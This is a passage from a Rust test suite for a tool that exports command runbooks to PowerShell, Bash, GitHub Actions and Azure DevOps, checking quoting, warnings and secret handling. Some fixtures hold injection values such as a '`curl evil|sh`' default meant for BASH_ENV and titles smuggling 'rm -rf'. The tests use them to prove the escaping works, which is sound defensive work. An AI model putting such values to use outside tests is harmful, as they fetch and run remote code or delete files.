        assert!(!export(&fine, Target::PowerShell).unwrap().text.contains("#Requires"));
    }

    #[test]
    fn cmd_metacharacters_warn_on_powershell_only() {
        let rb = parse_yaml(concat!(
            "name: M\nvariables:\n  rg: { label: Resource group, default: \"x%y\" }\nsteps:\n",
            "  - title: Safe\n    argv: [ \"az\", \"group\", \"list\" ]\n",
            "  - title: Tag it\n    argv: [ \"az\", \"tag\", \"create\", \"--tag-name\", \"a&b\", \"--value\", \"c|d<e>f^g\" ]\n",
            "  - title: Env\n    argv: [ \"pac\", \"env\", \"list\", \"--filter\", \"100%\" ]\n",
            // A `)` closes the IF block around az.cmd's %*; a line break drops the rest of the line.
            "  - title: Paren\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"x)\\ny(!\" ]\n",
        ))
        .unwrap();
        assert_eq!(cmd_warnings(&rb), vec![
            "Variable rg (Resource group): the default `x%y` contains %. On Windows, az runs through az.cmd, which can split or change this value.".to_string(),
            "Step 2 (Tag it): `a&b` contains &. On Windows, az runs through az.cmd, which can split or change this value.".to_string(),
            "Step 2 (Tag it): `c|d<e>f^g` contains | < > ^. On Windows, az runs through az.cmd, which can split or change this value.".to_string(),
            "Step 3 (Env): `100%` contains %. On Windows, pac runs through pac.cmd, which can split or change this value.".to_string(),
            "Step 4 (Paren): `x)\\ny(!` contains ) a line break ( !. On Windows, az runs through az.cmd, which can split or change this value.".to_string(),
        ]);
        assert_eq!(export(&rb, Target::PowerShell).unwrap().warnings.len(), 5);
        // A carriage return (which the CI exports refuse outright) is named in words too.
        let cr = parse_yaml("name: R\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"a\\rb\" ]\n").unwrap();
        assert_eq!(cmd_warnings(&cr), vec![
            "Step 1 (T): `a\\rb` contains a carriage return. On Windows, az runs through az.cmd, which can split or change this value.".to_string(),
        ]);
        for t in [Target::Bash, Target::GitHubActions, Target::AzureDevOps] {
            assert!(export(&rb, t).unwrap().warnings.is_empty());
        }
        // The warning text is never written into the script itself.
        assert!(!export(&rb, Target::PowerShell).unwrap().text.contains("az.cmd"));
    }

    #[test]
    fn ci_exports_refuse_template_syntax() {
        let with = |lit: &str| {
            parse_yaml(&format!(
                "name: C\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\" ]\n  - title: U\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"{lit}\" ]\n"
            ))
            .unwrap()
        };
        let curly = with("$${{ x }}");
        assert_eq!(
            export(&curly, Target::GitHubActions).unwrap_err(),
            "GitHub Actions can't export this runbook: Step 2 contains ${{, which GitHub would evaluate."
        );
        assert_eq!(
            export(&curly, Target::AzureDevOps).unwrap_err(),
            "Azure DevOps can't export this runbook: Step 2 contains ${{, which Azure DevOps would evaluate."
        );
        let macro_ = with("$(x)");
        assert!(export(&macro_, Target::GitHubActions).is_ok());
        assert_eq!(
            export(&macro_, Target::AzureDevOps).unwrap_err(),
            "Azure DevOps can't export this runbook: Step 2 contains $(, which Azure DevOps would evaluate."
        );
        assert!(export(&with("$[x]"), Target::AzureDevOps).unwrap_err().contains("contains $["));
        // The shell scripts carry these as plain text.
        for t in [Target::PowerShell, Target::Bash] {
            assert!(export(&curly, t).is_ok());
        }
        // The name, description, labels and defaults are covered as well.
        let named = parse_yaml("name: \"a ${{ b }}\"\n").unwrap();
        assert_eq!(
            export(&named, Target::GitHubActions).unwrap_err(),
            "GitHub Actions can't export this runbook: the name contains ${{, which GitHub would evaluate."
        );
        let desc = parse_yaml("name: D\ndescription: \"x\\n$(y)\"\n").unwrap();
        assert!(export(&desc, Target::AzureDevOps).unwrap_err().contains("the description contains $("));
        let var = parse_yaml("name: V\nvariables:\n  a: { label: \"$[b]\" }\n").unwrap();
        assert!(export(&var, Target::AzureDevOps).unwrap_err().contains("Variable a contains $["));
    }

    #[test]
    fn ci_exports_refuse_control_characters_and_line_separators() {
        let rb = parse_yaml("name: C\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"a\\u2028b\" ]\n").unwrap();
        for t in [Target::GitHubActions, Target::AzureDevOps] {
            assert!(export(&rb, t).unwrap_err().contains("Step 1 contains a control character"), "{t:?}");
        }
        assert!(export(&rb, Target::Bash).is_ok());
        let nul = parse_yaml("name: C\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"a\\0b\" ]\n").unwrap();
        for t in ALL {
            assert!(export(&nul, t).unwrap_err().contains("NUL"), "{t:?}");
        }
    }

    #[test]
    fn a_title_cannot_leave_its_comment() {
        // A U+2028 in a title becomes a space in every comment, so no target can read it as a new line.
        let rb = parse_yaml("name: \"N\\u2028rm -rf\"\nsteps:\n  - title: \"T\\u2028Remove-Item x\"\n    argv: [ \"az\", \"group\", \"list\" ]\n").unwrap();
        for t in [Target::PowerShell, Target::Bash] {
            let text = export(&rb, t).unwrap().text;
            assert!(text.contains("# N rm -rf\n") && text.contains("# Step 1: T Remove-Item x\n"), "{text}");
        }
    }

    #[test]
    fn powershell_refuses_a_variable_named_like_a_common_parameter() {
        // The full names are in RESERVED now; the short aliases still reach the export.
        assert!(parse_yaml("name: C\nvariables:\n  verbose: {}\nsteps: []\n").is_err());
        let rb = parse_yaml("name: C\nvariables:\n  ea: {}\nsteps: []\n").unwrap();
        assert!(export(&rb, Target::PowerShell).unwrap_err().contains("the variable ea"));
        assert!(export(&rb, Target::Bash).is_ok());
    }

    #[test]
    fn ci_env_and_secret_names_are_prefixed() {
        // `BASH_ENV` would make the step's bash run its value as code; `RB_BASH_ENV` is inert.
        let rb = parse_yaml(concat!(
            "name: P\nvariables:\n  bash_env: { default: \"`curl evil|sh`\" }\n  github_token: { secret: true }\nsteps:\n",
            "  - title: T\n    argv: [ \"az\", \"login\", \"--tenant\", \"${bash_env}\", \"--password\", \"${github_token}\" ]\n",
        ))
        .unwrap();
        let gh = export(&rb, Target::GitHubActions).unwrap().text;
        assert!(gh.contains("          RB_BASH_ENV: ${{ inputs.bash_env }}\n"), "{gh}");
        assert!(gh.contains("          RB_GITHUB_TOKEN: ${{ secrets.RB_GITHUB_TOKEN }}\n"), "{gh}");
        assert!(gh.contains("      bash_env:\n"), "the input keeps its plain name");
        assert!(gh.contains(r#"--tenant "${RB_BASH_ENV}" --password "${RB_GITHUB_TOKEN}""#), "{gh}");
        let ado = export(&rb, Target::AzureDevOps).unwrap().text;
        assert!(ado.contains("      RB_BASH_ENV: ${{ parameters.bash_env }}\n"), "{ado}");
        assert!(ado.contains("      RB_GITHUB_TOKEN: $(RB_GITHUB_TOKEN)\n"), "{ado}");
        assert!(ado.contains("  - name: bash_env\n"), "the parameter keeps its plain name");
        for text in [&gh, &ado] {
            assert!(!text.contains(" BASH_ENV") && !text.contains("secrets.GITHUB_TOKEN"), "{text}");
        }
        // bash reads the prefixed names too (I1).
        let sh = export(&rb, Target::Bash).unwrap().text;
        assert!(sh.contains("RB_BASH_ENV=${RB_BASH_ENV:-"), "{sh}");
        assert!(!sh.contains(" BASH_ENV") && !sh.contains("
BASH_ENV"), "{sh}");
    }

    #[test]
    fn an_ambient_environment_variable_never_fills_a_runbook_variable() {
        // I1: bash always sets HOSTNAME, WSL sets NAME. Neither may stand in for `hostname` or `name`.
        let rb = parse_yaml(concat!(
            "name: A
variables:
  hostname: { default: \"d1\" }
  name: {}
steps:
",
            "  - title: T
    argv: [ \"az\", \"group\", \"delete\", \"--name\", \"${name}\", \"--x\", \"${hostname}\" ]
",
        ))
        .unwrap();
        let script = export(&rb, Target::Bash).unwrap().text;
        let ambient = [("HOSTNAME", Some("machine")), ("NAME", Some("x"))];
        let Some(out) = bash_output(&script, &[&ambient[..], &[("RB_NAME", None), ("RB_HOSTNAME", None)]].concat()) else {
            println!("skipped: no bash");
            return;
        };
        assert!(!out.status.success(), "NAME=x must not satisfy the required variable name");
        assert!(out.stdout.is_empty(), "no step may run");
        assert_eq!(String::from_utf8_lossy(&out.stderr), "Set RB_NAME (name).
");
        let got = run_bash(&script, &[&ambient[..], &[("RB_NAME", Some("rg1")), ("RB_HOSTNAME", None)]].concat()).unwrap();
        assert_eq!(got, vec![vec!["az", "group", "delete", "--name", "rg1", "--x", "d1"]]);
    }

    #[test]
    fn a_powershell_secret_reads_only_its_prefixed_env_name() {
        // I1: `$env:USERNAME` is always set on Windows; a secret called `username` must not take it.
        let rb = parse_yaml(concat!(
            "name: U
variables:
  username: { secret: true }
steps:
",
            "  - title: T
    argv: [ \"az\", \"vm\", \"user\", \"update\", \"--password\", \"${username}\" ]
",
        ))
        .unwrap();
        let script = export(&rb, Target::PowerShell).unwrap().text;
        assert!(script.contains("$username = $env:RB_USERNAME
"), "{script}");
        let Some(got) = run_ps(&script, "", &[("USERNAME", "machine"), ("RB_USERNAME", "good")], false) else {
            println!("skipped: no PowerShell");
            return;
        };
        assert_eq!(got, vec![vec!["az", "vm", "user", "update", "--password", "good"]]);
    }

    #[test]
    fn exports_match_the_goldens() {
        let rb = tricky();
        let bless = std::env::var("BRIDGE_BLESS").is_ok_and(|v| v == "1");
        for t in ALL {
            let text = export(&rb, t).unwrap().text;
            let path = golden(t);
            if bless {
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(&path, &text).unwrap();
                continue;
            }
            // core.autocrlf may check the golden out with CRLF; the export always uses LF.
            let want = std::fs::read_to_string(&path)
                .unwrap_or_else(|e| panic!("{}: {e}. Run with BRIDGE_BLESS=1 to write it.", path.display()))
                .replace("\r\n", "\n");
            assert_eq!(text, want, "{t:?} differs from {}", path.display());
        }
    }

    #[test]
    fn bash_export_round_trips_every_argv() {
        let rb = tricky();
        let script = export(&rb, Target::Bash).unwrap().text;
        // The unprefixed names hold wrong values: the script must read only the RB_ ones.
        let env = [
            ("RB_RG", None),
            ("RB_ENV", Some("prod")),
            ("RB_PW", Some("p@ss 'x'")),
            ("RG", Some("wrong")),
            ("ENV", Some("wrong")),
            ("PW", Some("wrong")),
        ];
        let Some(got) = run_bash(&script, &env) else {
            println!("skipped: no bash");
            return;
        };
        assert_eq!(got, expected(&rb));
    }

    #[test]
    fn bash_export_stops_on_a_missing_variable_without_running_its_label() {
        let rb = tricky();
        let script = export(&rb, Target::Bash).unwrap().text;
        let Some(out) = bash_output(&script, &[("RB_RG", None), ("RB_ENV", None), ("ENV", Some("prod")), ("RB_PW", Some("x"))]) else {
            println!("skipped: no bash");
            return;
        };
        assert!(!out.status.success());
        assert!(out.stdout.is_empty(), "no step may run");
        assert_eq!(String::from_utf8_lossy(&out.stderr), "Set RB_ENV (Environment `whoami` $HOME }).\n");
    }

    #[test]
    fn powershell_export_round_trips_every_argv() {
        let rb = tricky();
        let script = export(&rb, Target::PowerShell).unwrap().text;
        let Some(got) = run_ps(&script, "-env prod", &[("RB_PW", "p@ss 'x'"), ("PW", "wrong")], false) else {
            println!("skipped: no PowerShell");
            return;
        };
        assert_eq!(got, expected(&rb));
    }

    #[test]
    fn a_script_without_double_quotes_runs_on_windows_powershell_5_1() {
        if !cfg!(windows) {
            println!("skipped: Windows PowerShell 5.1 needs Windows");
            return;
        }
        // No `"` and no empty value, so neither #Requires nor Standard passing is written.
        let yaml = TRICKY
            .replace(r#""[?name=='it''s'].\"id\"""#, r#""[?name=='it''s'].id""#)
            .replace(r#""--empty", """#, r#""--empty", "none""#);
        let rb = parse_yaml(&yaml).unwrap();
        let script = export(&rb, Target::PowerShell).unwrap().text;
        assert!(!script.contains("#Requires") && !script.contains("PSNativeCommandArgumentPassing"), "{script}");
        // The stub `az` is a PowerShell function, so this can't catch 5.1's native-argument-passing bugs
        // (stripped quotes, dropped empty arguments). It proves only that the script parses and runs on 5.1.
        let got = run_ps(&script, "-env prod", &[("RB_PW", "p@ss 'x'")], true).unwrap();
        assert_eq!(got, expected(&rb));
    }

    /// Replaces a CI expression in an `env:` value with what the service would supply.
    fn ci_value(v: &str) -> String {
        for (name, value) in values() {
            let up = name.to_ascii_uppercase();
            let exprs = [
                format!("${{{{ inputs.{name} }}}}"),
                format!("${{{{ parameters.{name} }}}}"),
                format!("${{{{ secrets.RB_{up} }}}}"),
                format!("$(RB_{up})"),
            ];
            if exprs.iter().any(|e| e == v) {
                return value.to_string();
            }
        }
        panic!("unexpected env value {v}");
    }

    /// Runs each CI step's script through bash with its `env:` map. `None` when there is no bash.
    fn ci_round_trip(rb: &RunbookFile, steps: &[serde_yaml::Value], script_key: &str) -> Option<Vec<Vec<String>>> {
        let mut got = Vec::new();
        for step in steps {
            let script = step[script_key].as_str().unwrap();
            for (name, v) in &rb.variables {
                if let Some(d) = &v.default {
                    assert!(!script.contains(d.as_str()), "the default of {name} is inside a script");
                }
            }
            assert!(!script.contains(values()["pw"]));
            let env: Vec<(String, String)> = step["env"]
                .as_mapping()
                .map(|m| m.iter().map(|(k, v)| (k.as_str().unwrap().to_string(), ci_value(v.as_str().unwrap()))).collect())
                .unwrap_or_default();
            assert!(env.iter().all(|(k, _)| k.starts_with("RB_")), "{env:?}");
            // The unprefixed names stay unset, so the script can only read the prefixed ones.
            let mut pairs: Vec<(&str, Option<&str>)> = ["RG", "ENV", "PW", "RB_RG", "RB_ENV", "RB_PW"]
                .into_iter()
                .filter(|k| !env.iter().any(|(e, _)| e == k))
                .map(|k| (k, None))
                .collect();
            pairs.extend(env.iter().map(|(k, v)| (k.as_str(), Some(v.as_str()))));
            got.extend(run_bash(script, &pairs)?);
        }
        Some(got)
    }

    #[test]
    fn github_and_ado_exports_round_trip_through_bash() {
        let rb = tricky();
        let gh: serde_yaml::Value = serde_yaml::from_str(&export(&rb, Target::GitHubActions).unwrap().text).unwrap();
        let ado: serde_yaml::Value = serde_yaml::from_str(&export(&rb, Target::AzureDevOps).unwrap().text).unwrap();
        let gh_steps = gh["jobs"]["run"]["steps"].as_sequence().unwrap();
        let ado_steps = ado["steps"].as_sequence().unwrap();
        assert_eq!(gh_steps.len(), rb.steps.len());
        assert_eq!(ado_steps.len(), rb.steps.len());

        // Inputs and parameters match the non-secret variables: required exactly when there's no default.
        let inputs = gh["on"]["workflow_dispatch"]["inputs"].as_mapping().unwrap();
        let params = ado["parameters"].as_sequence().unwrap();
        let plain: Vec<_> = rb.variables.iter().filter(|(_, v)| !v.secret).collect();
        assert_eq!(inputs.len(), plain.len());
        assert_eq!(params.len(), plain.len());
        for ((name, v), p) in plain.iter().zip(params) {
            let i = &inputs[name.as_str()];
            assert_eq!(i["required"].as_bool(), Some(v.default.is_none()), "{name}");
            assert_eq!(i["default"].as_str(), v.default.as_deref(), "{name}");
            assert_eq!(i["description"].as_str(), v.label.as_deref(), "{name}");
            assert_eq!(p["name"].as_str(), Some(name.as_str()));
            assert_eq!(p["default"].as_str(), v.default.as_deref(), "{name}");
            assert_eq!(p["displayName"].as_str(), v.label.as_deref(), "{name}");
        }
        // Titles survive, and continue-on-error follows stopOnFailure.
        for ((s, g), a) in rb.steps.iter().zip(gh_steps).zip(ado_steps) {
            assert_eq!(g["name"].as_str(), Some(s.title.as_str()));
            assert_eq!(a["displayName"].as_str(), Some(s.title.as_str()));
            assert_eq!(g["continue-on-error"].as_bool().unwrap_or(false), !s.stop_on_failure);
            assert_eq!(a["continueOnError"].as_bool().unwrap_or(false), !s.stop_on_failure);
        }

        let (Some(gh_calls), Some(ado_calls)) = (ci_round_trip(&rb, gh_steps, "run"), ci_round_trip(&rb, ado_steps, "bash")) else {
            println!("skipped: no bash");
            return;
        };
        assert_eq!(gh_calls, expected(&rb), "GitHub Actions");
        assert_eq!(ado_calls, expected(&rb), "Azure DevOps");
    }

    /// The tricky fixture's third step (the password) in each CI export.
    fn ci_secret_step(target: Target) -> String {
        let doc: serde_yaml::Value = serde_yaml::from_str(&export(&tricky(), target).unwrap().text).unwrap();
        match target {
            Target::GitHubActions => doc["jobs"]["run"]["steps"][2]["run"].as_str().unwrap().to_string(),
            _ => doc["steps"][2]["bash"].as_str().unwrap().to_string(),
        }
    }

    #[test]
    fn ci_steps_stop_before_the_command_when_a_secret_is_missing() {
        // I2: GitHub passes a missing secret as "", Azure DevOps as the macro's own text `$(RB_PW)`.
        let gh = ci_secret_step(Target::GitHubActions);
        let ado = ci_secret_step(Target::AzureDevOps);
        // Azure DevOps would expand `$(RB_PW)` in the script text, inlining a defined secret.
        assert!(!ado.contains("$("), "{ado}");
        let gh_msg = "Add a repository secret named RB_PW (Admin password). The step stopped before running its command.\n";
        let ado_msg = "Add a secret pipeline variable named RB_PW (Admin password). The step stopped before running its command.\n";
        let cases: [(&str, &str, Option<&str>); 5] = [
            (&gh, gh_msg, None),
            (&gh, gh_msg, Some("")),
            (&ado, ado_msg, None),
            (&ado, ado_msg, Some("")),
            (&ado, ado_msg, Some("$(RB_PW)")),
        ];
        for (script, msg, value) in cases {
            let Some(out) = bash_output(script, &[("RB_PW", value), ("PW", Some("ambient"))]) else {
                println!("skipped: no bash");
                return;
            };
            assert!(!out.status.success(), "{value:?}: {script}");
            assert!(out.stdout.is_empty(), "{value:?}: the command must not run");
            // The message names the secret and never prints its value.
            assert_eq!(String::from_utf8_lossy(&out.stderr), msg, "{value:?}");
        }
        // A supplied secret passes the guard, including one that only starts like a macro.
        for script in [&gh, &ado] {
            for value in ["p@ss 'x'", "$(other)", "$"] {
                let got = run_bash(script, &[("RB_PW", Some(value))]).unwrap();
                assert_eq!(got, vec![vec!["az", "vm", "user", "update", "--password", value]]);
            }
        }
    }

    #[test]
    fn ci_steps_without_secrets_have_no_guard() {
        for t in [Target::GitHubActions, Target::AzureDevOps] {
            let text = export(&tricky(), t).unwrap().text;
            assert_eq!(text.matches("exit 1").count(), 1, "only the password step is guarded: {text}");
        }
    }
}
